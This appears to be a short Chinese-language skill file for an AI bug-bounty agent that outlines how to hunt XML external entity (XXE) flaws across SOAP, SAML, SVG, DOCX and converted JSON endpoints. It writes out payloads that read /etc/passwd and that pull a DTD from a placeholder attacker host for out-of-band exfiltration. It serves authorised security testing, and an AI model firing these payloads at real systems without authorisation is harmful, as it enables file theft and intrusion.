---
name: hunt-xxe
description: XXE 狩猎：XML 入口全试（SOAP/SAML/SVG/DOCX/Content-Type 转换），盲打必须 OOB 或 local-DTD 报错外带。
source: elementalsouls/Claude-BugHunter (CC-BY-4.0), distilled
---

# Hunt XXE

## Crown jewels
- 文件解析管线：DOCX/XLSX/SVG 上传、PDF 生成、数据导入
- SOAP/SAML/RSS 端点、Accept: application/xml 的 API
- JSON-only 端点的 Content-Type 转换（JSON→XML 同构）

## Hard evidence gate
- 解析器错误信息含实体引用不算洞；要文件内容回显、OOB 回调或 local-DTD 错误外带
- 盲 XXE 必须有 OOB DNS/HTTP 命中或参数实体两段式外带成功

## Methodology
1. 先探 XML 解析是否开启：最小合法 XML + 良性实体，看回显变化
2. In-band：`<!ENTITY x SYSTEM "file:///etc/passwd">` 读回显
3. Blind：参数实体外带 `<!ENTITY % dtd SYSTEM "http://you/x.dtd"> %dtd;`
4. 零出网环境：repurpose local DTD（jar/system dtd）触发错误信息外带
5. DOCX/XLSX：往 `[Content_Types].xml` 或 document.xml 注实体；SVG 当 XML 直接打
6. JSON 端点：Content-Type 换 application/xml，body 转同构 XML

## Evidence
- 记录文件内容片段或 OOB 命中；provenance 标 target_native
